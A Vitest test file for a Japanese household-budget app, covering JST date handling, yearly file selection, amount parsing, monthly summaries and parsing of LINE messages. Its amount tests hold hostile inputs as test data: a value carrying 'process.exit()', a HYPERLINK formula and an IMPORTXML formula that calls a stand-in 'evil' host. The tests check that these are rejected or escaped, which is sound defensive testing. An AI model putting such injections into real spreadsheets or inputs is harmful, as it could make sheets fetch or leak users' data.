import { describe, expect, it } from "vitest";
import { addDaysIso, endOfMonthIso, isLastDayOfMonth, nextMonthSameDay, nowJst, todayIso } from "../src/lib/date";
import { pickFileForYear, summarizeMonth, yearOfName } from "../src/lib/summary";
import { amountValue, evaluate, normalizeAmount, safeText } from "../src/lib/amount";
import { parseLineText } from "../src/lib/lineParser";
import type { EntryWithValues } from "../src/lib/types";

describe("date", () => {
  it("日本時間で日付を出す（UTC 15:00 以降は翌日）", () => {
    expect(todayIso(new Date("2026-12-31T15:00:00Z"))).toBe("2027-01-01");
    expect(nowJst(new Date("2026-12-14T00:00:00Z")).weekday).toBe(1); // 月曜 9:00 JST
    expect(nowJst(new Date("2026-12-14T00:00:00Z")).hour).toBe(9);
  });
  it("月末判定と翌月同日", () => {
    expect(isLastDayOfMonth(new Date("2026-02-28T03:00:00Z"))).toBe(true);
    expect(isLastDayOfMonth(new Date("2026-02-27T03:00:00Z"))).toBe(false);
    expect(nextMonthSameDay("2026-01-31")).toBe("2026-02-28");
    expect(nextMonthSameDay("2026-12-15")).toBe("2027-01-15");
    expect(endOfMonthIso(2028, 2)).toBe("2028-02-29");
    expect(addDaysIso("2026-03-01", -1)).toBe("2026-02-28");
  });
});

describe("pickFileForYear（HOME 初期表示の選び方）", () => {
  const f = (year: number, modifiedTime: string, id = String(year)) => ({ id, year, modifiedTime });
  it("今年があれば今年、同名が複数なら更新日時が最新", () => {
    const files = [f(2026, "2026-01-01", "a"), f(2026, "2026-06-01", "b"), f(2025, "2026-12-01", "c")];
    expect(pickFileForYear(files, 2026)?.id).toBe("b");
  });
  it("今年が無ければ今年に一番近い年", () => {
    expect(pickFileForYear([f(2023, "x"), f(2025, "x")], 2026)?.year).toBe(2025);
    expect(pickFileForYear([f(2024, "x"), f(2028, "x")], 2026)?.year).toBe(2028); // 同じ距離なら新しい年
  });
  it("無ければ null", () => {
    expect(pickFileForYear([], 2026)).toBeNull();
  });
  it("ファイル名から年を読む", () => {
    expect(yearOfName("2026年家計簿_山田")).toBe(2026);
    expect(yearOfName("家計簿")).toBeNull();
  });
});

describe("amount", () => {
  it("式の評価", () => {
    expect(evaluate("1000-640")).toBe(360);
    expect(evaluate("(1+2)*3")).toBe(9);
    expect(evaluate("1/0")).toBeNull();
    expect(evaluate("1+")).toBeNull();
    expect(amountValue("=299*2")).toBe(598);
  });
  it("危険な入力は受け付けない", () => {
    expect(normalizeAmount("1;process.exit()")).toBeNull();
    expect(normalizeAmount("=HYPERLINK(\"x\")")).toBeNull();
    expect(normalizeAmount("")).toBeNull();
  });
  it("内容に入れた数式はシートで実行されない", () => {
    expect(safeText('=IMPORTXML("http://evil","//a")')).toBe('\'=IMPORTXML("http://evil","//a")');
    expect(safeText("-1件")).toBe("'-1件");
    expect(safeText("ランチ")).toBe("ランチ");
  });
  it("全角・円・カンマ", () => {
    expect(normalizeAmount("１，０００円")).toBe("1000");
    expect(normalizeAmount("-500")).toBe("-500");
    expect(normalizeAmount("209×2")).toBe("=209*2");
  });
});

describe("summarizeMonth", () => {
  const e = (title: string, v: Partial<EntryWithValues["values"]>): EntryWithValues => ({
    no: 1, date: "2026-01-01", accountTitle: title, content: "",
    incomeTemp: "0", incomeFixed: "0", expense: "0", expenseFixed: "0",
    values: { incomeTemp: 0, incomeFixed: 0, expense: 0, expenseFixed: 0, ...v },
  });
  it("定期込みで勘定科目毎に集計し、割り勘のマイナスも差し引く", () => {
    const s = summarizeMonth(1, [
      e("食費", { expense: 1000 }),
      e("食費", { expense: -500 }),
      e("家賃", { expenseFixed: 100000 }),
      e("定期収入", { incomeFixed: 2000 }),
      e("収入", { incomeTemp: 1000 }),
    ]);
    expect(s.expenseByTitle).toEqual({ 食費: 500, 家賃: 100000 });
    expect(s.expenseTotal).toBe(100500);
    expect(s.incomeTotal).toBe(3000);
  });
});

describe("LINE の解析（境界）", () => {
  const opts = { isValidTitle: (t: string) => ["食費", "家賃", "趣味費"].includes(t), now: new Date("2026-03-05T03:00:00Z") };
  it("存在しない日付はエラーにして、以降は直前の日付のまま", () => {
    const r = parseLineText("2/30\nご飯、食費、100", opts);
    expect(r.errors).toHaveLength(1);
    expect(r.entries[0].date).toBe("2026-03-05");
  });
  it("「うち」の前に支出が無いとエラー", () => {
    expect(parseLineText("うち、タバコ、趣味費、640", opts).errors).toHaveLength(1);
  });
  it("旧書式「内容、勘定科目、定期、金額」と、定期収入を科目に書く旧書式は使えない", () => {
    const r = parseLineText("家賃、家賃、定期、100,000", opts);
    expect(r.entries).toEqual([]);
    expect(r.errors).toHaveLength(1);
    expect(parseLineText("給与、定期収入、2000", opts).entries).toEqual([]);
  });
  it("金額の桁区切りの「,」で項目がずれない（区切りは全角の「、」だけ）", () => {
    const r = parseLineText("ご飯、食費、1,000", opts);
    expect(r.errors).toEqual([]);
    expect(r.entries[0].expense).toBe("1000");
    // 区切りが半角の「,」だけの行は読まない
    const half = parseLineText("ご飯,食費,1,000", opts);
    expect(half.entries).toEqual([]);
    expect(half.errors).toHaveLength(1);
  });
});

import { allowedTitles, sharedDisplayName } from "../src/lib/summary";

describe("共有名", () => {
  it("指定があれば「(共有)」を自動で付ける。無ければそのまま共有", () => {
    expect(sharedDisplayName(2026, "山田家")).toBe("2026年家計簿_山田家(共有)");
    expect(sharedDisplayName(2026, "山田家(共有)")).toBe("2026年家計簿_山田家(共有)");
    expect(sharedDisplayName(2026, "  ")).toBeNull();
    expect(sharedDisplayName(2026, undefined)).toBeNull();
  });
  it("できた名前は年の読み取りに使える形", () => {
    expect(yearOfName(sharedDisplayName(2027, "家")!)).toBe(2027);
  });
});

describe("勘定科目（共通／個別／シート別）", () => {
  const t = allowedTitles(["食費"], ["ジム代"], ["旅行費"]);
  it("共通・シート別・個別のどれでも選べる", () => {
    expect(t.choices).toEqual(["食費", "ジム代", "旅行費"]);
    expect(t.allowed.has("旅行費")).toBe(true);
    expect(t.allowed.has("不明")).toBe(false);
  });
  it("個別にしか無い科目だけ、使ったときにシート別へ追加する", () => {
    expect(t.toRegister("旅行費")).toEqual(["旅行費"]);
    expect(t.toRegister("ジム代")).toEqual([]);
    expect(t.toRegister("食費")).toEqual([]);
  });
});
